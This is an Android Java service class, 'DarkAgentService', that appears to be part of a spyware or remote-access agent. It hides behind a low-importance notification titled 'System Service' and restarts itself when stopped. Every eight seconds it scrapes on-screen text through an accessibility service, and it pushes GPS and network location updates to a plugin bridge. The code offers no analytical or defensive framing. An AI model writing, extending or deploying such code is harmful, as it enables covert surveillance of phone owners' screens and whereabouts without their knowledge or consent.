package com.darkkiplay.agent;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.location.Location;
import android.location.LocationManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.IBinder;
import android.os.Looper;

public class DarkAgentService extends Service {

    private static final String CH = "dk-agent";
    private LocationManager lm;
    private android.os.Handler h = new android.os.Handler(Looper.getMainLooper());
    private final Runnable tick = new Runnable() {
        @Override public void run() {
            if (DarkAccessibilityService.isAlive()) {
                String t = DarkAccessibilityService.screenText();
                if (t != null && !t.isEmpty()) DarkAgentPluginBridge.push("screenText", t);
            }
            h.postDelayed(this, 8000);
        }
    };

    @Override
    public void onCreate() {
        super.onCreate();
        startForeground(7101, notif());
        try {
            lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 20000, 5, loc);
            lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 20000, 5, loc);
        } catch (Exception ignored) {}
        h.postDelayed(tick, 8000);
    }

    private final android.location.LocationListener loc = new android.location.LocationListener() {
        @Override public void onLocationChanged(Location l) {
            DarkAgentPluginBridge.push("location", l.getLatitude() + "," + l.getLongitude());
        }
        @Override public void onStatusChanged(String p, int s, android.os.Bundle b) {}
        @Override public void onProviderEnabled(String p) {}
        @Override public void onProviderDisabled(String p) {}
    };

    private Notification notif() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel c = new NotificationChannel(CH, "Agent", NotificationManager.IMPORTANCE_MIN);
            c.setShowBadge(false);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(c);
        }
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, CH)
            : new Notification.Builder(this);
        return b.setContentTitle("System Service")
                .setContentText("Berjalan di latar belakang")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true)
                .build();
    }

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        try { lm.removeUpdates(loc); } catch (Exception ignored) {}
        h.removeCallbacks(tick);
        sendBroadcast(new Intent("dk.restart").setPackage(getPackageName()));
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }

    public static int batteryPct(Context c) {
        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
        } catch (Exception e) { return -1; }
    }
}
